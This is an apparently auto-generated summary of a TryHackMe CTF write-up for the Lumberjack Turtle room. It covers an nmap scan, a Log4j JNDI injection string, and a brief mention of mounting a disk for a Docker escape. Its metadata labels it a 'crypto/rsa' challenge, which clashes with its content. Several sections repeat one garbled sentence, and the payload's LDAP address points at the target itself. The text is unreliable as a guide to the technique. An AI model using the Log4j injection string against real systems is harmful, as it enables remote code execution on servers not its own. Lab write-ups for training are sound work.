# Enumeration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-47C7679923783ADE`
> Repository: psechoPATH/Tryhackme-Writeup
> Original path: Lumberjack_Turtle.md
> Source: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Lumberjack_Turtle.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

we will use this as payload so we have here a log4j vulnerabilty let's try get shell

## Concept

we will use this as payload so we have here a log4j vulnerabilty let's try get shell

## Objective

Reproduce the documented solution for Enumeration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Log4j Detection
- Docker escape and privilege.

## Tools

nmap, docker

## Phases

### analysis: Nmap

We see that we have 2 open ports 80, 22

**Expected:** PORT   STATE SERVICE     VERSION
22/tcp open  ssh         OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 6a:a1:2d:13:6c:8f:3a:2d:e3:ed:84:f4:c7:bf:20:32 (RSA)
|   256 1d:ac:5b:d6:7c:0c:7b:5b:d4:fe:e8:fc:a1:6a:df:7a (ECDSA)
|_  256 13:ee:51:78:41:7e:3f:54:3b:9a:24:9b:06:e2:d5:14 (ED25519)
80/tcp open  nagios-nsca Nagios NSCA
|_http-title: Site doesn't have a title (text/plain;charset=UTF-8).
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).

### analysis: Log4j Detection

we will use this as payload so we have here a log4j vulnerabilty let's try get shell

Documented artifact:
${jndi:ldap://{target_ip}:4444}

### privilege_escalation: Docker escape and privilege.

Let's try find the real flag and voila got real root flag

Documented artifact:
we will mount dev/xvda in tmp 

Fun flag

## Source

- Repository: `psechoPATH/Tryhackme-Writeup`
- Path: `Lumberjack_Turtle.md`
- Commit: `22b348e8c79bd1af6a9746f353f40c2ad3908469`
- URL: https://github.com/psechoPATH/Tryhackme-Writeup/blob/22b348e8c79bd1af6a9746f353f40c2ad3908469/Lumberjack_Turtle.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
